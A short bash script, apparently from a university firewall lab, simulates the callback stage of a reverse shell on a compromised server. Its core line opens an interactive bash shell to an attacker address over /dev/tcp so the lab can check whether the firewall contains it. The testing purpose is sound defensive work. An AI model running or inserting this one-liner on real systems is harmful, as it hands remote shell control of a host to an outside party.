#!/bin/bash
# Liga de retorno do servidor para o atacante — a segunda etapa da reverse shell
# (TP2, task 4). Representa o efeito do comando injetado por hijack: o servidor
# comprometido abre uma ligacao de saida para o atacante e entrega-lhe uma shell.
#
# Correr no SERVIDOR (tp4-servidor) representa um servidor ja comprometido, o que
# torna o ensaio reproduzivel sem depender de acertar seq/ack da sessao Telnet.
# Para a cadeia completa com hijack, ver hijack_reverse_shell.py.
#
# Uso (dentro do servidor):
#   bash /ataques/reverse_shell/dial_back.sh [ip_atacante] [porta]
#
# O que a firewall ve e decide: SYN de saida servidores->clientes para a porta
# do atacante. Rotulo reverse_shell (detetor em `reverse_shell_*`, ou politica no
# perfil `defendida`). Se for contido, este comando bloqueia/falha a ligar.
set -u
ATACANTE=${1:-10.44.10.20}
PORTA=${2:-9090}

echo "[dial_back] $(date -u +%H:%M:%S) a tentar reverse shell para ${ATACANTE}:${PORTA}"
# Timeout para nao ficar preso quando a firewall descarta o SYN.
timeout 10 bash -c "bash -i >& /dev/tcp/${ATACANTE}/${PORTA} 0>&1" \
    && echo "[dial_back] ligacao estabelecida (ataque conseguiu)" \
    || echo "[dial_back] $(date -u +%H:%M:%S) ligacao falhou/contida (defesa funcionou)"
